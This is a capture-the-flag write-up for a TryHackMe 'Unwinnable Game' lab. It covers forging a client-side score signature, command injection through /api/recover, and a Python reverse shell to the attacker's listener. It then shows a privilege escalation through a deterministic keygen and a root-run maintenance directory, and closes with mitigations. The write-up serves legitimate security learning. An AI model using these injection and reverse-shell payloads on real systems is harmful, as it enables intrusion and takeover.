
---  
title: "Advent of Cyber 2026 SQ1: The Unwinnable Game"  
description: "Take back the town's files, work your way onto the machine behind the portal, and find out who's really running it."  
date: "2026-12-08"  
categories: [TryHackMe, Advent of Cyber, Write-Up]  
draft: false
---


![The Unwinnable Game](images/challenge-title-bar.png)

## Executive Summary & Attack Chain

This challenge starts with a "rigged" browser game and recovery portal where standard play and guessing lead nowhere. Starting from an unwinnable front-end, we inspect client-side JavaScript to unlock session access and exploit unsanitized command concatenation in an API endpoint to gain working-user access. We then pivot to a privileged user through a deterministic key generator and verify root execution via a watched maintenance directory, achieving full machine control.

> **Chain:** `Initial Discovery` -> `Foothold` -> `Privilege Escalation`

Challenge link: [TryHackMe AoC 2026 Sidequests](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)

---

## Phase 1: Enumeration & Discovery

### Inital OODA
* **Observe:** We are faced with a game no one can win, which strongly signals that "winning" by normal play is a decoy rather than the intended path.
* **Orient:** A web portal exposes `/vault`, but visiting it directly sends us back where we started, and we do not yet know what port or services are exposed on the host.
* **Decide:** Establish a baseline on the web application, inspect what the frontend reveals about how scores and session state are checked, and run a full TCP port scan so we do not miss active services or ports.
* **Act:** Scan all TCP ports (`0-65535`) with service/default-script detection, then inspect the web page and its client-side scripts.

```bash
nmap -sC -sV -p 0-65535 <TARGET_IP>
```

![Nmap scan, redacted](images/nmap-scan-redacted.png)

The scan identifies SSH on port 22 and a Python Werkzeug web server on port 31337 (Cypher Creek Ransom Portal), giving us a clear web target to inspect.

## **Phase 2: Initial Access**

### **Client-Side Logic & Session Forgery (/api/score -> /vault)**

Loading http://\<TARGET_IP\>:31337 presents the game, but playing normally cannot win it. Rather than grinding a broken game loop, the next question is how the browser proves a win to the backend. Viewing the page source reveals two scripts at the bottom:


```html  
<script src="/static/sha256.js"></script>  
<script src="/static/game.js"></script>
```

`sha256.js` provides hashing helpers, while `game.js` holds a hard-coded SCORE\_SECRET and a submitScore function that computes `hmacSha256Hex(SCORE_SECRET, String(finalScore))`, POSTs `{"score": ..., "sig": ...}` to `/api/score`, and redirects to `/vault` when `data.won` is truthy. Because the secret and hashing logic live client-side, we can use DevTools to inspect SCORE\_SECRET, compute candidate sig values, and send requests via curl until `/api/score` sets a winning session cookie.


1. Open DevTools, reload the page on the Network tab so the scripts load, and test SCORE_SECRET in the Console tab:

  ```js
    typeof SCORE_SECRET
    hmacSha256Hex("<SCORE_SECRET>", String(1))
  ```

2. Submit candidate score/signature pairs to /api/score using curl:

    ```bash
    curl -i -X POST http://<TARGET_IP>:31337/api/score \
      -H "Content-Type: application/json" \
      -d '{"score": <SCORE>, "sig": "<SIG_HEX>"}'
    ```

3. Once /api/score returns "won": true and a Set-Cookie: session=... header, use that session cookie to access /vault (either via curl or in the browser).


### **Command Injection on /api/recover & Reverse Shell**

Inside `/vault`, we get the first flag and a **File recovery** form with an example household (creekside\_inn). 

![Vault and first flag](images/vault-&-first-flag-redacted.png)

Testing 'creekside\_inn' and arbitrary strings like '@#$%\^' shows the form reports whether a bundle exists and prints plain status lines—suggesting a backend script handles the lookup. Guessing household names or spraying inputs won't scale, so the more useful question is whether the household value reaches a shell unescaped.

![Form output](images/form-output.png)

![Garbage in, etc.](images/garbage-in.png)

Appending `;id` to creekside_inn executes id and returns `uid=1001(relay)`, confirming OS command injection as relay.

![Command injection](images/cmd-injection-id.png)

Running one-off commands through curl gets awkward quickly once we want to explore directories or read files interactively, so spawning a reverse shell back to a listener is much cleaner. Because the target runs Python (Werkzeug ... Python/3.12.3), a Python TCP reverse shell is a practical payload, and `--data-urlencode` keeps shell characters properly encoded in `application/x-www-form-urlencoded.`

1. Start a listener on your attack/VPN machine:
    
    ```bash
    nc -lvnp <PORT>
    ```

2. Trigger the reverse shell via /api/recover:

    ```bash
    curl -i -X POST http://<TARGET_IP>:31337/api/recover \
      -b "session=<SESSION_COOKIE>" \
      -H "Content-Type: application/x-www-form-urlencoded" \
      --data-urlencode 'household=creekside_inn;python3 -c '\''import socket,subprocess,os;s=socket.socket();s.connect(("<VPN_IP>",<PORT>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])'\'''
    ```

3. Upgrade the raw shell to a PTY:

    ```bash
    python3 -c 'import pty; pty.spawn("/bin/bash")'
    ```

**Terminal stability note:** Raw reverse shells lack proper TTY line discipline, so pressing Ctrl+C often gets caught locally and kicks you back to your workstation terminal instead of interrupting a remote command. For tighter control after spawning the PTY, press Ctrl+Z to background the shell, run stty raw \-echo; fg on your local terminal, and set export TERM=xterm inside the remote shell.

## **Phase 3: Lateral Movement & Privilege Escalation**

### **OODA on the Foothold**

* **Observe:** We now have an interactive shell as relay starting in /home/relay/relay-app.  
* **Orient:** /root is restricted, sudo \-l asks for relay's password. Are there any other users we can pivot to?
* **Decide:** Collect the relay flag, inspect /home/relay/*, and look for local privilege or account-pivot paths.  
* **Act:** Inspect files and directories in /home/relay/*, /home

### **Finding user.txt & pivoting to a privileged user**

Moving up from /home/relay/relay-app to /home/relay reveals user.txt (the second flag).

```bash  
cd /home/relay && ls -la  
cat /home/relay/user.txt
```

Inspecting `app.py` shows `/api/recover` concatenates household into `/opt/cypher-stream/recover.sh` via `subprocess.check_output(cmd, shell=True, ...)`. Checking `/opt/cypher-stream` turns up the third flag along with `keygen.py`. Reading `keygen.py` shows that it derives the operator password deterministically by hashing `socket.gethostname() + ROTATION_SALT` with SHA-256 and taking the first 16 characters. Because the salt and algorithm are readable locally, anyone who can read `keygen.py` can compute the password and switch to operator via su, unlocking operator.txt (the fourth flag) and `/home/operator/README`.

```bash  
ls -la /opt/cypher-stream  
cat /opt/cypher-stream/keygen.py  
python3 /opt/cypher-stream/keygen.py  
su - operator
```

### **Root Execution via `/home/operator/maintenance`**

`/home/operator/README` explains that `operator` does not have sudo, and any root-level action should be dropped into `maintenance/` to be picked up within a few seconds. Examining `relay-maintenance-runner.py` confirms it polls `/home/operator/maintenance`, checks for regular files `(stat.S\_ISREG)` owned by OPERATOR_UID, waits two seconds, runs them with `/bin/bash`, and deletes the file.  
Before reading sensitive files in `/root`, a good first check is a benign marker test that writes `id` to `/tmp/runner_check.txt` so we can verify timing, file cleanup, and effective `uid=0(root)` execution cleanly:

```bash  
printf '#!/bin/bash\nid > /tmp/runner_check.txt\n' \> /home/operator/maintenance/test_check.sh  
sleep 6  
cat /tmp/runner_check.txt  
rm -f /tmp/runner_check.txt
```

Once `uid=0(root)` is confirmed, we can use the same pattern to list `/root` and read the final flag file, cleaning up temporary output files in /tmp afterward:

```bash  
printf '#!/bin/bash\nls -la /root > /tmp/root_check.txt\n' > /home/operator/maintenance/list_root.sh  
sleep 6  
cat /tmp/root_check.txt
```

```bash  
printf '#!/bin/bash\ncat /root/<ROOT_FLAG_FILE\> > /tmp/root_flag.txt\n' > /home/operator/maintenance/read_flag.sh  
sleep 6  
cat /tmp/root_flag.txt  
rm -f /tmp/root_check.txt /tmp/root_flag.txt
```

## **Learning Log & Takeaways**

* **New Concepts & Tools Learned:**  
  * Bypassing client-side score/signature checks to obtain session state and reach a gated endpoint (/vault).  
  * Exploiting unsanitized string concatenation in shell=True via curl (--data-urlencode) and stabilizing a reverse shell with a PTY.  
  * Pivoting via deterministic credential derivation (keygen.py) and verifying privileged execution through a watched task directory.  
* **Mistake to Avoid Next Time:**  
  * Getting bogged down in decoy mechanics or losing shell stability—running the OODA loop and stabilizing the TTY early keeps investigation focused.  
* **Mitigation / Blue Team Fix:**  
  * **Avoid executing user-supplied scripts as root:** Replace arbitrary script execution in watched directories with explicit, allowlisted commands or tightly scoped services that follow least privilege.  
  * **Eliminate shell injection (shell=True):** Pass argument lists (subprocess.run(\[...\], shell=False)) and strictly validate/allowlist inputs instead of concatenating strings into a shell command.  
  * **Avoid deterministic credential derivation:** Generate cryptographically random secrets per deployment and store them in restricted files/secret stores rather than hashing a hostname with a static salt in source code.